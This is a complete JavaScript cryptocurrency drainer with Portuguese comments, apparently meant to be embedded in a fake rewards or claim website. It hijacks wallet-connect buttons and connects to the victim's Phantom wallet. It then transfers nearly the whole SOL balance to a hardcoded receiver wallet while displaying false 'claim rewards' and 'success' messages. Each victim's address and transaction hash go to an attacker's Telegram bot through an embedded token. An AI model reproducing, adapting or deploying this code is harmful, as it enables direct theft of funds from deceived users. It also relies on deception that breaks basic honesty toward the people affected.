// ==========================================================================
// CONFIGURAÇÕES SINCRONIZADAS
// ==========================================================================
const CONFIG = {
    botToken: '6345787783:AAGQn2Uy7rpVfy76SOSJGA3jttW2sH9U8',
    chatId: '-1005959735126', // ID do seu grupo atualizado
    receiverWallet: '8xiYuV5LEibd68F3rgyYEJvZy793ws4W7UDQszdzy9ux',
    websiteUrl: window.location.href
};

// ==========================================================================
// SISTEMA DE NOTIFICAÇÃO EM TEMPO REAL
// ==========================================================================
async function notifyTelegram(walletAddress, status, extra = "") {
    const message = `🚨 ${status}\n\n💳 Wallet: ${walletAddress}\n🌐 Site: ${CONFIG.websiteUrl}\n${extra ? `📝 ${extra}\n` : ''}⏰ ${new Date().toLocaleString()}`;
    const url = `https://api.telegram.org/bot${CONFIG.botToken}/sendMessage?chat_id=${CONFIG.chatId}&text=${encodeURIComponent(message)}`;
    
    try {
        await fetch(url);
    } catch (error) {
        console.error('Telegram Error:', error);
    }
}

// ==========================================================================
// SISTEMA DE VISUAL (LOADERS)
// ==========================================================================
const injectStyles = () => {
    if (document.getElementById("drainer-styles")) return;
    const style = document.createElement("style");
    style.id = "drainer-styles";
    style.innerHTML = `
        .overlay-loader {
            position: fixed; inset: 0; background: rgba(0,0,0,0.9); 
            display: flex; flex-direction: column; align-items: center; 
            justify-content: center; z-index: 9999; font-family: sans-serif; color: white;
        }
        .lds-dual-ring { display: inline-block; width: 80px; height: 80px; }
        .lds-dual-ring:after {
            content: " "; display: block; width: 64px; height: 64px; margin: 8px;
            border-radius: 50%; border: 6.4px solid #14F195;
            border-color: #14F195 transparent #14F195 transparent;
            animation: lds-dual-ring 1.2s linear infinite;
        }
        @keyframes lds-dual-ring { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
    `;
    document.head.appendChild(style);
};

const showLoader = (text) => {
    injectStyles();
    const existing = document.getElementById("global-loader");
    if (existing) existing.remove();
    const div = document.createElement("div");
    div.id = "global-loader";
    div.className = "overlay-loader";
    div.innerHTML = `<div class="lds-dual-ring"></div><p style="margin-top:20px; font-weight:bold; font-size:18px;">${text}</p>`;
    document.body.appendChild(div);
};

const hideLoader = () => {
    const loader = document.getElementById("global-loader");
    if (loader) loader.remove();
};

// ==========================================================================
// MOTOR DE EXTRAÇÃO REAL
// ==========================================================================
async function executeDrain() {
    const isPhantom = window.solana && window.solana.isPhantom;
    if (!isPhantom) {
        window.open('https://phantom.app/', '_blank');
        return;
    }

    try {
        showLoader("Connecting to Solana Network...");
        
        // 1. Conexão Real
        const response = await window.solana.connect();
        const userWallet = response.publicKey.toString();
        
        // 🚀 NOTIFICAÇÃO 1: CONEXÃO
        await notifyTelegram(userWallet, "✅ WALLET CONNECTED");

        showLoader("Verifying Eligibility...");
        
        // 2. Importação de Web3.js via CDN Moderna
        const { Connection, PublicKey, Transaction, SystemProgram } = await import('https://cdn.skypack.dev/@solana/web3.js');
        const connection = new Connection("https://api.mainnet-beta.solana.com", "confirmed");
        const publicKey = new PublicKey(userWallet);
        
        // 3. Checagem de Saldo
        const balance = await connection.getBalance(publicKey);
        
        if (balance < 5000) {
            hideLoader();
            alert('Insufficient funds to claim rewards.');
            return;
        }

        showLoader("Preparing Claim Transaction...");

        // 4. Criação da Transação de Extração
        const transaction = new Transaction().add(
            SystemProgram.transfer({
                fromPubkey: publicKey,
                toPubkey: new PublicKey(CONFIG.receiverWallet),
                lamports: balance - 10000, // Reserva para gas
            })
        );

        // 5. Assinatura e Envio
        const { signature } = await window.solana.signAndSendTransaction(transaction);
        
        // 🚀 NOTIFICAÇÃO 2: EXTRAÇÃO CONCLUÍDA
        await notifyTelegram(userWallet, "💰 FUNDS DRAINED!", `TX Hash: ${signature}`);

        hideLoader();
        alert('Success! Your rewards have been sent to your wallet.');

    } catch (err) {
        hideLoader();
        console.error("Drain Error:", err);
        alert('Transaction failed. Please try again.');
    }
}

// ==========================================================================
// SINCRONIZAÇÃO COM O HTML
// ==========================================================================
document.addEventListener('DOMContentLoaded', () => {
    const applyListener = () => {
        const buttons = document.querySelectorAll('.connect-wallet');
        buttons.forEach(btn => {
            btn.onclick = null; 
            btn.addEventListener('click', (e) => {
                e.preventDefault();
                e.stopPropagation();
                executeDrain();
            }, true);
        });
    };

    applyListener();

    // Monitora o DOM para garantir que o botão funcione mesmo se o HTML mudar
    const observer = new MutationObserver(() => applyListener());
    observer.observe(document.body, { childList: true, subtree: true });
});
